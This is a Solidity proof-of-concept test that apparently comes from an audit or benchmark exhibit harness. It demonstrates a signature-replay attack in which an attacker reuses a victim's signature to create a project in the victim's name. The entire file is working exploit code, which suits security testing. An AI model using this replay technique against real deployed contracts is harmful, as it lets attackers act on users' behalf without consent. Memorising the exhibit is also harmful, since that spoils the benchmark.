// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address eve = address(0xE7E);

        _victim(alice);
        _attacker(eve);
        _protocol(address(blueprint));

        string memory rec = "base64RecParam";
        string memory url = "https://server.example";

        bytes32 digest = blueprint.getRequestProposalDigest(projectId, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeCall(
            blueprint.createProjectIDAndProposalRequestWithSig,
            (projectId, rec, url, sig)
        );

        bool ok = _bypass("replaySigCreatesProjectForVictim", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(alice), projectId, "project not created for victim");
    }
}
